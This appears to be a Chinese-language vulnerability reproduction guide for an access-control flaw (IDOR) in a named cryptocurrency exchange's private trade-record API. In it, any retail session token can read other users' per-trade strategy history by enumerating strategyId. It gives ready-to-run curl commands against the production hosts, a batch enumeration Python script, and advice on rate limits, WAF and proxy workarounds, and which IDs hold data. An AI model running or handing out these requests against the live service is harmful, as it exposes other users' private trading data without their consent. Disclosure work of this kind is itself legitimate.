# Bitunix /sfi 私有成交记录接口 IDOR（按 strategyId 水平越权）

## 一句话
`POST /sfi/api/private/v1/deal/record` 只校验「已登录」，直接信任请求体里的 `strategyId`，
不校验该策略是否属于调用者或被其跟单 → 任一普通零售账号可按连续小整数枚举，读取任意策略的逐笔成交明细。

## 前置条件
1. **任一有效零售会话令牌**：请求头 `Token: <TOKEN>`，且必须同时带 `VERSION: CRM`。无需管理员、无需 KYC、无需与目标策略存在跟单/订阅关系。
2. 出口可达 `api.bitunix.com`；白标镜像 `api.bitunixvip.com` / `api.bitunixvip.net` 同路径、响应逐字节同形，可任选其一复验。
3. 逐发间隔 ≥3–5s（实测 50 发内零 429）。

## 步骤 0 · 正控（证明令牌有效且本人名下无策略）
```bash
curl -sk --noproxy '*' -D - \
  -H 'Token: <TOKEN>' -H 'VERSION: CRM' \
  'https://api.bitunix.com/sfi/api/private/v1/account/statistic'
```
判据：`{"code":0,"data":{"marketValue":"0","available":"10","lastDayPnl":"0","totalPnl":"0","roi":"0"}}`
（134B / sha16=`a6e46d49acda091b`）。`marketValue=0` 说明本人无策略/无持仓，正好当「本人基线」。

## 步骤 1 · 核心复现（读他人策略逐笔成交）
```bash
curl -sk --noproxy '*' -D - \
  -H 'Token: <TOKEN>' -H 'VERSION: CRM' -H 'Content-Type: application/json' \
  --data '{"strategyId":20}' \
  'https://api.bitunix.com/sfi/api/private/v1/deal/record'
```
判据：HTTP 200 / `code:0`，`data.records[]` 每条含
`symbol` / `orderTime` / `side` / `avgPrice` / `amount` / `dealStatus`，并带 `total`、`totalPage`、`page`。
实测 strategyId=20 → 1299B、23 条 ADAUSDT 逐笔（含 2026-10-14T20:30:02Z、2026-10-07T20:30:03Z）。

## 步骤 2 · 归属证明（缺这步不能定论）
```bash
curl -sk --noproxy '*' \
  'https://api.bitunix.com/sfi/api/public/v1/userInfo?strategyId=20'
```
判据：返回的 `nickname` 与调用者本人账号不一致；再比对公开 `public/v1/detail?strategyId=20`
的 `marketValue/pnl` 与本人 `account/statistic` 的 `marketValue=0`（实测该策略 marketValue=183.7436、pnl=-114.9272）。
两者共同成立才说明「策略不属于调用者」。

## 步骤 3 · 门控对照（证明只校验登录）
```bash
# 用随机 32 hex 当令牌，同 body
curl -sk --noproxy '*' -H 'Token: 0123456789abcdef0123456789abcdef' -H 'VERSION: CRM' \
  -H 'Content-Type: application/json' --data '{"strategyId":1}' \
  'https://api.bitunixvip.com/sfi/api/private/v1/deal/record'
# → {"code":10002,"msg":"Not-logged-in"}   (64B / sha16=43c15ae325e627ad)

# 缺 strategyId
curl ... --data '{}'   # → code:2 "strategyId must not be null" (74B)
```

## 步骤 4 · 阴性对照（证明响应随 id 真实分叉）
对 `strategyId = 2,4,5,7,8,9,10,12,999999999` 逐发 → 均 200 / 103B / sha16=`c8e4c9a5a7bdb821`，
空 `records`，与本人空基线**逐字节同形**。反之命中的 id 体积/条数显著不同（221B / 220B / 350B / 1299B…），
说明不是「恒回同一模板」的假阳性。

## 批量枚举脚本
```python
#!/usr/bin/env python3
# Bitunix /sfi/api/private/v1/deal/record 按 strategyId 枚举他人逐笔成交（授权测试用）
import os, sys, json, time, hashlib, warnings
import requests
warnings.filterwarnings("ignore")

TOKEN = os.environ["BTX_TOKEN"]                 # 任一零售账号令牌，勿落盘/勿外传
BASE  = os.environ.get("BTX_BASE", "https://api.bitunix.com")
PROXY = os.environ.get("BTX_PROXY")             # 例 http://<proxy>:443
IDS   = [int(x) for x in (sys.argv[1:] or ["1", "3", "13", "20", "100"])]
GAP   = float(os.environ.get("BTX_GAP", "5"))   # 逐发间隔秒

s = requests.Session()
s.trust_env = False                              # 忽略系统代理环境变量
s.verify = False                                 # 实测链路是 MITM 代理；直连可置 True
if PROXY:
    s.proxies = {"http": PROXY, "https": PROXY}
H = {"Token": TOKEN, "VERSION": "CRM", "Content-Type": "application/json",
     "User-Agent": "Mozilla/5.0"}

def deal(sid):
    r = s.post(f"{BASE}/sfi/api/private/v1/deal/record",
               headers=H, data=json.dumps({"strategyId": sid}), timeout=20)
    return r.status_code, len(r.content), hashlib.sha256(r.content).hexdigest()[:16], r.text

def userinfo(sid):
    r = s.get(f"{BASE}/sfi/api/public/v1/userInfo", params={"strategyId": sid},
              headers={"User-Agent": H["User-Agent"]}, timeout=20)
    try:
        return r.json().get("data", {}).get("nickname")
    except Exception:
        return None

for i, sid in enumerate(IDS):
    code, size, sha, body = deal(sid)
    try:
        j = json.loads(body)
    except Exception:
        j = {}
    recs = (j.get("data") or {}).get("records") or []
    print(json.dumps({"strategyId": sid, "http": code, "bytes": size, "sha16": sha,
                      "code": j.get("code"), "records": len(recs),
                      "nickname": userinfo(sid) if recs else None,
                      "sample": recs[:1]}, ensure_ascii=False))
    if i != len(IDS) - 1:
        time.sleep(GAP)
```

## 判据汇总
- **成立**：`code=0` 且 `data.records` 非空；`userInfo` 昵称 ≠ 本人；本人 `marketValue=0`；随机令牌回 10002；无数据 id 回与本人基线同形的空列表。
- **不成立**：命中 id 的响应与本人空基线逐字节同形；或能证明调用者就是该 strategy 的 owner；或接口对非归属 id 返回 403/业务错误码（而非空列表）。

## 常见失败原因
| 现象 | 原因 / 处置 |
|---|---|
| `code:10002 Not-logged-in` | 令牌失效、复制时带空格、或漏了 `VERSION: CRM` 头 |
| `code:2 strategyId must not be null` | body 不是合法 JSON，或用了 form 编码；必须 `application/json` + `{"strategyId":N}` |
| 一直空列表且体积恒 103B | 该 id 确实无成交/不存在；换连续小整数（1/3/13/20/100 为实测有数据），先做步骤 4 的基线比对 |
| 返回 HTML / 「Access denied」 | 被边缘/WAF 或中间代理拦截，不是业务响应；显式指定代理、`trust_env=False`、必要时换宿主域 |
| 429 / 连接被断 | 放慢到 ≥5–8s/发，单 IP 串行 |
| `.vip.com` 行为不同 | 三者是镜像，若某个域异常先换 `api.bitunix.com` 复验；注意白标网关前缀陷阱（见同任务阴性条目） |

## 增量边界（写报告时别夸大）
公开 `public/v1/detail` 本来就暴露聚合 `pnl/roi/marketValue/totalInvest` 与 `symbolStatistic`；
本条新增的是**逐笔成交流水 + 任意 strategyId 枚举**。
不含余额、入金、提现数据；「前端公开策略页是否调用该 private 接口」未静态证实（客户端语料 grep 未命中），
不要在报告里断言该接口被前端正常调用。